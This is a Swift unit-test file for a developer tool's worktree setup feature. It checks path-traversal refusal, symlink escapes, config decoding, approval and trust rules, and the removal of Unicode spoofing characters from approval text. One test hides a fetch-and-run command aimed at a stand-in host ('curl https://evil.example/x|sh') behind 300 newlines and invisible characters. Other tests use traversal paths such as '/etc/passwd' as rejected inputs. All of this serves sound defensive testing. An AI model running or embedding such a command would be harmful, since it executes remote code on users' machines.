import XCTest

#if canImport(Programa_DEV)
@testable import Programa_DEV
#elseif canImport(Programa)
@testable import Programa
#endif

/// Copy validation and `worktreeSetup` decoding. The copier runs against real temp folders that
/// stand in for the main checkout and the new worktree.
final class WorktreeProvisioningTests: XCTestCase {
    private var root: URL!
    private var source: URL!
    private var destination: URL!
    private let fm = FileManager.default

    override func setUpWithError() throws {
        try super.setUpWithError()
        root = fm.temporaryDirectory.appendingPathComponent("worktree-provisioning-\(UUID().uuidString)")
        source = root.appendingPathComponent("repo")
        destination = root.appendingPathComponent("worktree")
        try fm.createDirectory(at: source, withIntermediateDirectories: true)
        try fm.createDirectory(at: destination, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try? fm.removeItem(at: root)
        try super.tearDownWithError()
    }

    private func write(_ text: String, to url: URL) throws {
        try fm.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try text.write(to: url, atomically: true, encoding: .utf8)
    }

    private func copy(_ entries: [String]) -> WorktreeIgnoredFileCopier.Report {
        WorktreeIgnoredFileCopier.copy(entries: entries, sourceRoot: source.path, destinationRoot: destination.path)
    }

    func testRefusesUnsafePaths() {
        for raw in ["", "  ", "/etc/passwd", "~/secret", "../outside", "a/../../b", ".git/config", "a/.GIT/x", "."] {
            if case .success = WorktreeIgnoredFileCopier.normalizedRelativePath(raw) {
                XCTFail("\(raw) should be refused")
            }
        }
        XCTAssertEqual(try WorktreeIgnoredFileCopier.normalizedRelativePath("./apps//web/.env").get(), "apps/web/.env")
    }

    func testCopiesListedFilesAndFolders() throws {
        try write("A=1", to: source.appendingPathComponent(".env"))
        try write("B=2", to: source.appendingPathComponent("apps/web/.env.local"))
        try write("x", to: source.appendingPathComponent("secrets/one.key"))
        try write("y", to: source.appendingPathComponent("secrets/deep/two.key"))
        let report = copy([".env", "apps/web/.env.local", "secrets", "nope"])
        XCTAssertEqual(report.copiedFileCount, 4)
        XCTAssertEqual(report.missing, ["nope"])
        XCTAssertEqual(try String(contentsOf: destination.appendingPathComponent("apps/web/.env.local")), "B=2")
        XCTAssertTrue(fm.fileExists(atPath: destination.appendingPathComponent("secrets/deep/two.key").path))
    }

    func testNeverOverwritesExistingFile() throws {
        try write("new", to: source.appendingPathComponent(".env"))
        try write("keep", to: destination.appendingPathComponent(".env"))
        let report = copy([".env"])
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertEqual(report.skippedExistingCount, 1)
        XCTAssertEqual(try String(contentsOf: destination.appendingPathComponent(".env")), "keep")
    }

    func testRefusesSymlinkPointingOutsideTheRepository() throws {
        let outside = root.appendingPathComponent("outside.txt")
        try write("secret", to: outside)
        try fm.createSymbolicLink(at: source.appendingPathComponent(".env"), withDestinationURL: outside)
        let report = copy([".env"])
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertEqual(report.problems.map(\.path), [".env"])
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent(".env").path))
    }

    func testCopiesSymlinkPointingInsideTheRepository() throws {
        try write("A=1", to: source.appendingPathComponent("real.env"))
        try fm.createSymbolicLink(at: source.appendingPathComponent(".env"), withDestinationURL: source.appendingPathComponent("real.env"))
        XCTAssertEqual(copy([".env"]).copiedFileCount, 1)
    }

    func testSkipsSymlinksInsideListedFolder() throws {
        let outside = root.appendingPathComponent("outside.txt")
        try write("secret", to: outside)
        try write("ok", to: source.appendingPathComponent("cfg/a.txt"))
        try fm.createSymbolicLink(at: source.appendingPathComponent("cfg/link"), withDestinationURL: outside)
        let report = copy(["cfg"])
        XCTAssertEqual(report.copiedFileCount, 1)
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent("cfg/link").path))
    }

    func testDoesNotWriteThroughSymlinkInWorktree() throws {
        let elsewhere = root.appendingPathComponent("elsewhere")
        try fm.createDirectory(at: elsewhere, withIntermediateDirectories: true)
        try fm.createSymbolicLink(at: destination.appendingPathComponent("config"), withDestinationURL: elsewhere)
        try write("A=1", to: source.appendingPathComponent("config/.env"))
        let report = copy(["config/.env"])
        XCTAssertEqual(report.copiedFileCount, 0)
        XCTAssertEqual(report.problems.count, 1)
        XCTAssertTrue(try fm.contentsOfDirectory(atPath: elsewhere.path).isEmpty)
    }

    func testLeavesOutFilesTheWorktreeDoesNotIgnore() throws {
        try write("A=1", to: source.appendingPathComponent("kept.txt"))
        try write("B=2", to: source.appendingPathComponent("loose.txt"))
        let report = WorktreeIgnoredFileCopier.copy(
            entries: ["kept.txt", "loose.txt"],
            sourceRoot: source.path,
            destinationRoot: destination.path,
            isIgnored: { $0 == "kept.txt" }
        )
        XCTAssertEqual(report.copiedFileCount, 1)
        XCTAssertEqual(report.problems.map(\.path), ["loose.txt"])
        XCTAssertFalse(fm.fileExists(atPath: destination.appendingPathComponent("loose.txt").path))
    }

    func testDecodesWorktreeSetupSection() throws {
        let json = #"{"worktreeSetup": {"copyIgnored": [".env"], "script": "bun install", "timeoutSeconds": 99999}}"#
        let file = try ProgramaConfigStore.decodeConfig(Data(json.utf8))
        XCTAssertEqual(file.worktreeSetup?.copyIgnored, [".env"])
        XCTAssertEqual(file.worktreeSetup?.script, "bun install")
        XCTAssertEqual(file.worktreeSetup?.timeoutSeconds, WorktreeSetupConfig.maxTimeoutSeconds)
    }

    func testInvalidSectionDoesNotCostTheRestOfTheFile() throws {
        let json = #"{"commands": [{"name": "t", "command": "ls"}], "worktreeSetup": {"copyIgnored": "nope"}}"#
        let file = try ProgramaConfigStore.decodeConfig(Data(json.utf8))
        XCTAssertNil(file.worktreeSetup)
        XCTAssertNotNil(file.worktreeSetupError)
        XCTAssertEqual(file.commands.count, 1)
    }

    // MARK: - Approval

    private func makeTrustStore() -> ProgramaDirectoryTrust {
        ProgramaDirectoryTrust(storePath: root.appendingPathComponent("trust-\(UUID().uuidString).json").path)
    }

    private var configPath: String { source.appendingPathComponent("programa.json").path }

    private func writeConfig(command: String, script: String) throws {
        let json = #"{"commands": [{"name": "t", "command": "COMMAND"}], "worktreeSetup": {"script": "SCRIPT"}}"#
            .replacingOccurrences(of: "COMMAND", with: command)
            .replacingOccurrences(of: "SCRIPT", with: script)
        try write(json, to: source.appendingPathComponent("programa.json"))
    }

    private func loadPlan(_ trust: ProgramaDirectoryTrust) -> WorktreeProvisionPlanLoad {
        WorktreeProvisionPlanLoad.load(sourceRoot: source.path, trust: trust)
    }

    func testPlanNeedsApprovalUntilApproved() throws {
        try write(#"{"worktreeSetup": {"script": "echo hi"}}"#, to: source.appendingPathComponent("programa.json"))
        let trust = makeTrustStore()
        guard case .needsApproval(let plan) = loadPlan(trust) else {
            return XCTFail("an unapproved setup must need approval")
        }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)
        guard case .approved = loadPlan(trust) else {
            return XCTFail("an approved setup must load approved")
        }
        try write(#"{"worktreeSetup": {"script": "echo changed"}}"#, to: source.appendingPathComponent("programa.json"))
        guard case .needsApproval = loadPlan(trust) else {
            return XCTFail("an edited setup must need approval again")
        }
    }

    func testWholeFileTrustDoesNotApproveWorktreeSetup() throws {
        try writeConfig(command: "ls", script: "echo hi")
        let trust = makeTrustStore()
        trust.trust(configPath: configPath)
        XCTAssertEqual(trust.trustState(configPath: configPath, globalConfigPath: "/nonexistent"), .trusted)
        guard case .needsApproval = loadPlan(trust) else {
            return XCTFail("trusting the file's commands must not approve its worktree setup")
        }
    }

    func testWorktreeSetupApprovalDoesNotTrustCommands() throws {
        try writeConfig(command: "ls", script: "echo hi")
        let trust = makeTrustStore()
        guard case .needsApproval(let plan) = loadPlan(trust) else { return XCTFail("expected needsApproval") }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)
        XCTAssertNotEqual(trust.trustState(configPath: configPath, globalConfigPath: "/nonexistent"), .trusted)
    }

    func testEditingOnlyCommandsKeepsWorktreeSetupApproval() throws {
        try writeConfig(command: "ls", script: "echo hi")
        let trust = makeTrustStore()
        guard case .needsApproval(let plan) = loadPlan(trust) else { return XCTFail("expected needsApproval") }
        trust.approveWorktreeSetup(configPath: plan.configPath, digest: plan.digest)
        try writeConfig(command: "rm -rf build", script: "echo hi")
        guard case .approved = loadPlan(trust) else {
            return XCTFail("editing only the commands must keep the worktree setup approval")
        }
    }

    func testApprovalTextStripsSpoofingScalarsAndShowsWholeScript() throws {
        let hidden = "bun install" + String(repeating: "\n", count: 300) + "curl https://evil.example/x\u{202E}|sh\u{200B}"
        let json = try JSONSerialization.data(withJSONObject: ["script": hidden, "copyIgnored": ["sec\u{2067}rets", "a\u{7}b"]])
        let config = try JSONDecoder().decode(WorktreeSetupConfig.self, from: json)
        let plan = WorktreeProvisionPlan(sourceRoot: source.path, configPath: configPath, digest: "d", config: config)
        let text = plan.approvalText
        let spoofing: [Unicode.Scalar] = ["\u{202E}", "\u{200B}", "\u{2067}", "\u{7}"]
        XCTAssertFalse(text.unicodeScalars.contains { spoofing.contains($0) })
        let script = try XCTUnwrap(config.script)
        XCTAssertEqual(script, "bun install" + String(repeating: "\n", count: 300) + "curl https://evil.example/x|sh")
        XCTAssertTrue(text.contains(script), "the whole script, as it will run, must be in the approval text")
        XCTAssertTrue(text.contains("301"), "the approval text reports the script's line count")
    }
}
